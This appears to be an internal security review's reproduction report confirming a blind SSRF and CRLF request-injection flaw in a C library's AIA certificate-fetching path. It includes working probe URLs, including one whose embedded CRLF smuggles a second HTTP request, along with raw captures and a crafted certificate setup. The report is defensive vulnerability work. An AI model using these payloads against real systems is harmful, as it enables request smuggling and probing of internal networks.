# PASS-5 SSRF repro — P1 (AIA chase) confirmed on v0.5.16

Date: 2026-11-12 · Repro tree: `/home/team/ssrf-repro/ssh3-c` (v0.5.16 = 880a48a, local build, OpenSSL 3.5.0)
Verdict: **P1 CONFIRMED — both halves reproduced live**: blind SSRF (peer-chosen host:port, loopback and
private range) and HTTP request injection via CRLF in the caIssuers URL. No fix applied; repro-only.

## Path under test (production, no test hook)

`s3_ssh3_aia_chase_once()` → `s3_ssh3_aia_fetch_issuer()` → `s3_ssh3_aia_default_fetch()`
(`s3_ssh3_aia_set_fetch` never called) → `s3_https_fetch_to()` → `snprintf(req, ...,
"%s %.*s HTTP/1.1\r\nHost: %s\r\n" ..., path.data, host)` at `s3_https_fetch.c:362-368`.
`s3_https_url_split()` (`:45-101`) copies host and path **raw** — no byte filtering, no scheme/host/
private-address policy. AIA unit tests never dial out (fetch hook); this repro bypasses the hook.

## Layer 1 — fetcher direct (`repro_fetch.c`, mirrors the chase's exact call shape)

Three probes against three listeners on this box (python3, log raw bytes):

| # | URL (as the peer would control it) | Listener | Result |
|---|---|---|---|
| 1 | `http://127.0.0.1:9911/x HTTP/1.1\r\nX-Injected: ssh3-c-pass5\r\n\r\nGET /smuggled HTTP/1.1\r\nHost: smuggled.example\r\n\r\n` | 9911 | `rc=0 status=200` — **request injected** |
| 2 | `http://127.0.0.1:9912/ssrf-probe` | 9912 | `rc=0 status=200` — **dialed attacker port** |
| 3 | `http://172.16.12.45:9913/private-range-probe` (own private-range addr) | 9913 | `rc=0 status=200` — **private-range dial allowed** |

Raw capture, port 9911 probe 1 (hex confirms literal `0d:0a` from the URL):

```
GET /x HTTP/1.1
X-Injected: ssh3-c-pass5

GET /smuggled HTTP/1.1
Host: smuggled.example

 HTTP/1.1
Host: 127.0.0.1
User-Agent: ssh3-c
Accept: application/json
Connection: close
```

The CRLF broke out of the request line: one injected header plus a complete **second request**
(`GET /smuggled`) — classic smuggling shape toward any proxy/backend that shares the socket.

## Layer 2 — AIA chase end-to-end (`repro_aia.c`)

Chain: `leaf ← i1 ← root2(hidden)`; anchors store **empty**; i1 carries
`authorityInfoAccess=caIssuers;URI:http://127.0.0.1:9911/aia-repro-i1` (verified via openssl x509 -text).
Harness pushes `[leaf, i1]` as the presented stack, inits the chase with no fetch hook, `allow_cache=0`.

Output:
```
caissuers(i1) rc=0 url='http://127.0.0.1:9911/aia-repro-i1'
chase_once rc=-5 fetched=0          # declined: listener answered junk, not a cert — expected
```

Listener log: **second connection at 17:46:12**, request line `GET /aia-repro-i1 HTTP/1.1`,
User-Agent `ssh3-c` — the library dialed the URL taken straight from the peer's certificate.
The dial is the side effect the P1 is about; the chase's decline on junk is correct behavior and irrelevant
to the finding.

## Honest scope notes

- The **host-CRLF** variant (CRLF before the first `/`) was not demonstrated live: the port split
  (`strrchr(host, ':')`) makes such a host un-dialable, so only path-CRLF was fired. Same-class defect,
  same `snprintf` sink; fix must reject control bytes in both.
- No external traffic left this box; every dial hit local listeners.
- Not exercised: `https://` scheme (same sink, would need a TLS listener).

## Artifacts

- `/home/team/ssrf-repro/` — repro tree, `repro_fetch.c`, `repro_aia.c`, `listener.py`, certs, logs (`logs/port*.log`)
- P1 write-up: `pass5-line-review.md` §4 (`s3_ssh3_aia.c:328-354`, `s3_https_fetch.c:45-101,362-368`)
